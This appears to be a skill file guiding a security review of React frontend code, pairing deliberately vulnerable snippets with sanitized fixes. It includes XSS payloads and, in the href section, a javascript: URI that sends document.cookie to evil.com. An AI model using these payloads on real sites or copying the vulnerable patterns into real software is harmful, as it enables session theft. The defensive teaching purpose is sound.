---
name: react-frontend-security-review
description: >
  Review React frontend source code for security vulnerabilities including
  dangerouslySetInnerHTML XSS, href javascript: URI injection, state management secret
  exposure, API key bundling, postMessage handler XSS, URL-based injection in router
  params, and ref manipulation risks.
  Use when reviewing React frontend source code for security vulnerabilities.
---

# React Frontend Security Review

## Purpose

Systematically identify security vulnerabilities in React applications by examining JSX
rendering patterns, URL handling, state management, build configuration, cross-origin
messaging, client-side routing, and DOM ref usage. React's JSX escaping prevents many
XSS vectors by default, but specific patterns bypass these protections.

## Prerequisites

- Access to the target React source code and package.json
- Familiarity with React component lifecycle, hooks, and JSX compilation
- Understanding of the build toolchain (Webpack, Vite, Create React App, Next.js)
- Knowledge of state management libraries in use (Redux, Zustand, MobX, Context API)
- Awareness of the React Router version and configuration

## Core Workflow

### Phase 1: Inventory and Attack Surface Mapping

1. Identify all components that render user-controlled data from URL params, form inputs, or APIs
2. Map data flow from `useParams()`, `useSearchParams()`, `props`, API responses to JSX rendering
3. Review `package.json` for known vulnerable dependencies
4. Check build configuration for environment variable handling (`.env` files, `REACT_APP_*` prefix)
5. Catalog all third-party components that accept HTML or render rich content
6. Note React version — older versions have different escaping behavior
7. Search for `dangerouslySetInnerHTML`, `ref`, `createPortal`, and `postMessage` usage

### Phase 2: dangerouslySetInnerHTML XSS

React escapes JSX expressions by default, but `dangerouslySetInnerHTML` bypasses all protection.

**Vulnerable: rendering user HTML directly**
```jsx
// VULNERABLE — direct user input in dangerouslySetInnerHTML
function Comment({ body }) {
  return <div dangerouslySetInnerHTML={{ __html: body }} />;
  // If body = '<img src=x onerror=alert(document.cookie)>', XSS fires
}

// VULNERABLE — markdown rendering without sanitization
import { marked } from 'marked';
function Article({ content }) {
  const html = marked(content); // marked does NOT sanitize by default
  return <div dangerouslySetInnerHTML={{ __html: html }} />;
}

// VULNERABLE — rich text editor output rendered raw
function Preview({ editorHtml }) {
  return <div dangerouslySetInnerHTML={{ __html: editorHtml }} />;
}

// VULNERABLE — server-rendered HTML injected into component
function ServerContent({ htmlFromApi }) {
  return <div dangerouslySetInnerHTML={{ __html: htmlFromApi }} />;
}
```

**Secure alternatives:**
```jsx
// SECURE — use DOMPurify to sanitize HTML
import DOMPurify from 'dompurify';
function Comment({ body }) {
  const clean = DOMPurify.sanitize(body);
  return <div dangerouslySetInnerHTML={{ __html: clean }} />;
}

// SECURE — configure DOMPurify to strip dangerous tags
const clean = DOMPurify.sanitize(body, {
  ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'a', 'p', 'br'],
  ALLOWED_ATTR: ['href', 'title'],
});

// SECURE — use react-markdown (does not use dangerouslySetInnerHTML)
import ReactMarkdown from 'react-markdown';
function Article({ content }) {
  return <ReactMarkdown>{content}</ReactMarkdown>;
}

// SECURE — render text content directly (default React escaping)
function Comment({ body }) {
  return <div>{body}</div>; // auto-escaped, no XSS
}
```

### Phase 3: href javascript: URI Injection

React does NOT block `javascript:` URIs in `href` and `src` attributes.

**Vulnerable patterns:**
```jsx
// VULNERABLE — user-controlled href
function UserLink({ url, label }) {
  return <a href={url}>{label}</a>;
  // Attacker: url = "javascript:alert(document.cookie)"
}

// VULNERABLE — profile URL from API
function Profile({ user }) {
  return <a href={user.website}>{user.name}</a>;
  // If user.website = "javascript:fetch('https://evil.com/steal?c='+document.cookie)"
}

// VULNERABLE — dynamic src attribute
function Avatar({ imageUrl }) {
  return <img src={imageUrl} />;
  // While img src javascript: is blocked in modern browsers,
  // other elements (iframe, embed) may not be
}

// VULNERABLE — window.location assignment
function Redirect() {
  const target = new URLSearchParams(location.search).get('url');
  window.location.href = target; // open redirect + javascript: execution
}
```

**Secure alternatives:**
```jsx
// SECURE — validate URL scheme
function UserLink({ url, label }) {
  const safeUrl = /^https?:\/\//i.test(url) ? url : '#';
  return <a href={safeUrl}>{label}</a>;
}

// SECURE — URL validation helper
function sanitizeUrl(url) {
  try {
    const parsed = new URL(url);
    if (['http:', 'https:', 'mailto:'].includes(parsed.protocol)) {
      return url;
    }
  } catch {
    // invalid URL
  }
  return '#';
}

// SECURE — use rel="noopener noreferrer" for external links
function ExternalLink({ url, label }) {
  return <a href={sanitizeUrl(url)} rel="noopener noreferrer" target="_blank">{label}</a>;
}
```

### Phase 4: State Management Secret Exposure

**Vulnerable: secrets in client-side state**
```jsx
// VULNERABLE — API keys in Redux/state (bundled into client JS)
const initialState = { apiKey: process.env.REACT_APP_API_KEY };

// VULNERABLE — all REACT_APP_* vars embedded in client bundle
// .env: REACT_APP_API_SECRET=secret_key_here

// VULNERABLE — hardcoded tokens in source
const headers = { Authorization: 'Bearer eyJhbGciOiJIUzI1NiJ9...' };
```

**Secure alternatives:**
```jsx
// SECURE — backend proxy holds secret keys; client never sees them
const response = await fetch('/api/proxy', {
  method: 'POST', body: JSON.stringify({ query }),
  credentials: 'include', // send session cookie
});

// SECURE — only publishable keys client-side (pk_live_*, not sk_live_*)
// SECURE — tokens from auth flow via httpOnly cookies, not hardcoded
```

### Phase 5: postMessage Handler XSS

**Vulnerable: unvalidated message handlers**
```jsx
// VULNERABLE — no origin check on postMessage
useEffect(() => {
  window.addEventListener('message', (event) => {
    // No origin verification!
    setContent(event.data.html); // later rendered with dangerouslySetInnerHTML
  });
}, []);

// VULNERABLE — executing code from postMessage
useEffect(() => {
  window.addEventListener('message', (event) => {
    if (event.data.type === 'eval') {
      eval(event.data.code); // RCE via postMessage
    }
  });
}, []);

// VULNERABLE — updating state from any origin
window.addEventListener('message', (event) => {
  dispatch({ type: event.data.action, payload: event.data.payload });
});
```

**Secure alternatives:**
```jsx
// SECURE — validate origin strictly
useEffect(() => {
  const handler = (event) => {
    if (event.origin !== 'https://trusted.example.com') return;

    // Validate message structure
    if (typeof event.data !== 'object' || !event.data.type) return;

    switch (event.data.type) {
      case 'update':
        setContent(DOMPurify.sanitize(event.data.html));
        break;
      default:
        console.warn('Unknown message type:', event.data.type);
    }
  };

  window.addEventListener('message', handler);
  return () => window.removeEventListener('message', handler);
}, []);

// SECURE — use structured clone validation
const isValidMessage = (data) => {
  return data && typeof data.type === 'string'
    && ALLOWED_TYPES.includes(data.type);
};
```

### Phase 6: URL-Based Injection via Router Params

**Vulnerable: rendering route params without sanitization**
```jsx
// VULNERABLE — route param rendered as HTML
function UserPage() {
  const { username } = useParams();
  return <div dangerouslySetInnerHTML={{ __html: `Welcome ${username}` }} />;
  // URL: /user/<img src=x onerror=alert(1)>
}

// VULNERABLE — search params in reflected content
function SearchResults() {
  const [params] = useSearchParams();
  const query = params.get('q');
  document.title = `Results for ${query}`; // DOM manipulation
  return <h1>Results for: {query}</h1>; // This is safe (auto-escaped)
}

// VULNERABLE — URL hash used in rendering
function HashContent() {
  const hash = window.location.hash.slice(1);
  return <div dangerouslySetInnerHTML={{ __html: decodeURIComponent(hash) }} />;
}

// VULNERABLE — path traversal in dynamic imports
const component = useParams().component;
const Module = React.lazy(() => import(`./components/${component}`));
// Attacker may load unintended components
```

**Secure alternatives:**
```jsx
// SECURE — render params as text (React auto-escapes)
function UserPage() {
  const { username } = useParams();
  return <div>Welcome {username}</div>; // auto-escaped
}

// SECURE — validate params against expected patterns
function UserPage() {
  const { username } = useParams();
  if (!/^[a-zA-Z0-9_-]+$/.test(username)) {
    return <Navigate to="/404" />;
  }
  return <div>Welcome {username}</div>;
}

// SECURE — allowlist for dynamic imports
const ALLOWED_COMPONENTS = ['Dashboard', 'Profile', 'Settings'];
function DynamicPage() {
  const { component } = useParams();
  if (!ALLOWED_COMPONENTS.includes(component)) {
    return <Navigate to="/404" />;
  }
  const Module = React.lazy(() => import(`./components/${component}`));
  return <Suspense fallback={<Loading />}><Module /></Suspense>;
}
```

### Phase 7: Ref Manipulation and Third-Party Component Risks

**Vulnerable: direct DOM manipulation via refs**
```jsx
// VULNERABLE — innerHTML via ref
function RichContent({ html }) {
  const divRef = useRef(null);
  useEffect(() => {
    divRef.current.innerHTML = html; // bypasses React's escaping
  }, [html]);
  return <div ref={divRef} />;
}

// VULNERABLE — third-party WYSIWYG editor with XSS
import ReactQuill from 'react-quill';
function Editor({ content }) {
  return <ReactQuill value={content} />; // check if editor sanitizes output
}

// VULNERABLE — event handler injection via ref
const inputRef = useRef();
inputRef.current.setAttribute('onfocus', userInput); // event handler XSS
```

**Secure alternatives:**
```jsx
// SECURE — use DOMPurify when setting innerHTML via ref
function RichContent({ html }) {
  const divRef = useRef(null);
  useEffect(() => {
    divRef.current.innerHTML = DOMPurify.sanitize(html);
  }, [html]);
  return <div ref={divRef} />;
}

// SECURE — audit third-party editor sanitization
// Verify editor library sanitizes output before rendering
// Test with payloads: <img src=x onerror=alert(1)>

// SECURE — never use setAttribute for event handlers
// Use React event props instead: onClick, onFocus, etc.
```

## Quick Reference

| Vulnerability Class     | Dangerous Pattern                          | Secure Alternative                          |
|------------------------|--------------------------------------------|---------------------------------------------|
| XSS via HTML           | `dangerouslySetInnerHTML={{ __html: input }}` | DOMPurify.sanitize(), text rendering       |
| javascript: URI        | `<a href={userUrl}>` without validation    | URL scheme allowlist validation             |
| Secret Exposure        | `REACT_APP_*` secrets in bundle            | Backend proxy, publishable keys only        |
| postMessage XSS       | No `event.origin` check                   | Origin validation, message type allowlist   |
| Router Param Injection | Params in `dangerouslySetInnerHTML`        | Default JSX rendering (auto-escaped)        |
| Ref DOM Manipulation   | `ref.current.innerHTML = userInput`        | DOMPurify sanitization, React rendering     |
| Dynamic Import         | `import(\`./\${userInput}\`)`              | Component name allowlist                    |

## Constraints

- This skill covers static source code analysis only — not runtime testing or browser-based scanning
- React's JSX escaping prevents most XSS — focus review on explicit bypass patterns
- `dangerouslySetInnerHTML` is the primary React-specific XSS vector
- Server-side rendering (SSR) with Next.js has additional concerns covered in the Next.js skill
- Third-party component libraries may introduce their own XSS vectors — audit each
- Content Security Policy (CSP) headers should complement source code review
- React Native has a different security model — this skill covers web React only
- Build tool configuration (Webpack DefinePlugin, Vite env handling) affects secret exposure
